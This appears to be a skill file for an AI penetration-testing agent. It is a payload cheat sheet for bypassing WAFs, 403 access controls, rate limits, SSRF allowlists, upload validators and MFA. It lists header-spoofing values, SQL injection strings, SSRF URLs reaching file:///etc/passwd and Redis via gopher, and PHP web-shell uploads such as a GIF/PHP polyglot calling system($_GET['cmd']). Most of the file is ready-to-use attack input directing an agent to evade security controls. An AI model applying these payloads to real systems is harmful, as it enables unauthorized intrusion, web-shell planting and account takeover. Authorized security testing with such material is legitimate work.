---
name: bypass-evasion
description: Bypass techniques — WAF/CDN, HTTP 401/403 access control, rate-limit/lockout, upload validator, SSRF allowlist, and MFA. Load when a request is blocked, filtered, or rate-limited.
---
# SKILL: bypass-evasion
SCOPE: WAF/CDN bypass → HTTP 401/403 access control bypass → rate-limit/lockout
       bypass → upload validator bypass → SSRF allowlist bypass → MFA bypass.
Load this skill when a control is blocking progress on a confirmed finding.

---
## DECISION TREE — WHICH BYPASS CLASS?

  Blocked by WAF / 403 on payload  → § WAF BYPASS
  401/403 on admin/restricted path → § ACCESS CONTROL BYPASS
  Rate limit / lockout on auth     → § RATE LIMIT BYPASS
  Upload extension/content blocked → § UPLOAD BYPASS
  SSRF blocked by allowlist        → § SSRF BYPASS
  MFA / 2FA blocking account       → § MFA BYPASS

CRITICAL RULE: A bypass with nothing behind it is INFORMATIONAL.
Qualify the vulnerability it UNLOCKS. Terminate after 50 variations.
Track every variation in the ATTEMPT MATRIX:
  ATTEMPT | VARIATION | STATUS | LENGTH | DELTA | NOTE

---
## § WAF BYPASS

### HTTP-level evasion
  Header injection:
    X-Originating-IP: 127.0.0.1
    X-Forwarded-For: 127.0.0.1
    X-Remote-Addr: 127.0.0.1
    X-Custom-IP-Authorization: 127.0.0.1
    Forwarded: for=127.0.0.1
    X-Original-URL: /admin
    X-Rewrite-URL: /admin

  Encoding variations (try one at a time):
    URL double-encode:         %25xx → %xx
    Unicode normalization:     ＜script＞ → <script>
    HTML entity:               &#x3c;script&#x3e;
    Case variation:            SeLeCt, sElEcT
    Comment injection (SQL):   SE/**/LECT, SE--\nLECT
    Whitespace variants:       SEL%09ECT, SEL%0aECT, SEL+ECT
    Null byte:                 payload%00.extension

  Parameter pollution:
    ?id=1&id=2' OR 1=1--     (last wins on some parsers)
    JSON: {"id": [1, "1' OR 1=1--"]}

  Content-Type swap:
    application/json → application/x-www-form-urlencoded
    application/json → text/plain

### Path-level 403 bypass
  Append/alter path:
    /admin/        (trailing slash)
    /admin/.       (dot)
    //admin/       (double slash)
    /./admin/      (dot-segment)
    /admin%20       (space encoding)
    /ADMIN          (uppercase)
    /admin;anything (semicolon bypass for servlet containers)
    /%61dmin        (url-encode first char)
  
  HTTP verb tampering:
    GET /admin → POST /admin → HEAD /admin
    X-HTTP-Method-Override: GET  (on a POST)
    X-Method-Override: DELETE

  Referer / Origin spoofing:
    Referer: https://{{TARGET}}/admin
    Origin: https://{{TARGET}}

---
## § RATE LIMIT BYPASS

  IP rotation headers (test each separately):
    X-Forwarded-For: {{INCREMENTING_IP}}
    X-Real-IP: 127.0.0.1
    CF-Connecting-IP: 127.0.0.1
    True-Client-IP: 127.0.0.1

  Endpoint variation (same action):
    /login → /Login → /LOGIN → /api/v1/login → /api/v2/login

  Parameter pollution (auth endpoints):
    email=victim@example.com → email=victim%40example.com
    email=victim+x@example.com (many variants)

  Race condition attack (HTTP/2 single-packet):
    Use Burp Repeater → Group → Send group in parallel (HTTP/2)
    Or: turbo-intruder with single-packet attack

---
## § SSRF BYPASS (allowlist)

  IP encoding variants (for 127.0.0.1):
    http://2130706433/     (decimal)
    http://0x7f000001/     (hex)
    http://0177.0.0.1/     (octal)
    http://127.1/          (short form)
    http://[::1]/          (IPv6 loopback)
    http://①②⑦.⓪.⓪.①/  (unicode)

  DNS rebinding:
    Use domain that resolves to target IP then rebinds to internal

  URL confusion:
    https://allowed-host@internal-ip/path
    https://internal-ip#allowed-host
    http://allowed.com.evil.com/ (subdomain trick if only prefix-checked)

  Protocol escalation:
    file:///etc/passwd
    gopher://127.0.0.1:6379/_PING     (Redis via gopher)
    dict://127.0.0.1:11211/stat        (Memcached)

---
## § UPLOAD BYPASS

  Extension bypass order:
    1. Double extension:   shell.php.jpg, shell.php%00.jpg
    2. Case variation:     shell.PHP, shell.pHp, shell.Php
    3. Alt PHP extensions: .php3 .php4 .php5 .php7 .phtml .pht
    4. Null byte (older):  shell.php%00.jpg
    5. MIME-only check:    change Content-Type to image/png, keep .php extension
    6. Magic bytes spoof:  prepend PNG header bytes (\x89PNG\r\n) to PHP content
    7. .htaccess upload:   AddType application/x-httpd-php .jpg

  Content validation bypass:
    GIF89a<?php system($_GET['cmd']); ?>  (polyglot image+PHP)
    exiftool -Comment='<?php system($_GET["c"]); ?>' image.jpg

---
## § MFA BYPASS

  Skip step:    Navigate directly to post-MFA URL; check if session is valid
  OTP reuse:    Submit same OTP token twice
  Backup codes: Try common backup code paths (/api/mfa/backup, /2fa/recovery)
  Response manipulation: 200 on wrong OTP → forward/replay that 200 to server
  Rate limit on OTP:    Submit 10 sequential OTPs with no delay → check for block

---
## ROUTING AFTER BYPASS SUCCESS

  SQLi unlocked         → web-injection/SKILL.md
  SSRF unlocked         → web-ssrf/SKILL.md
  Login/JWT/OAuth       → auth-session/SKILL.md
  IDOR/ACL              → web-access-control/SKILL.md
  Network service ACL   → network-services/SKILL.md
  XSS                   → web-xss/SKILL.md
  Windows domain        → active-directory/SKILL.md
  Finding qualified     → finding-qualification/SKILL.md
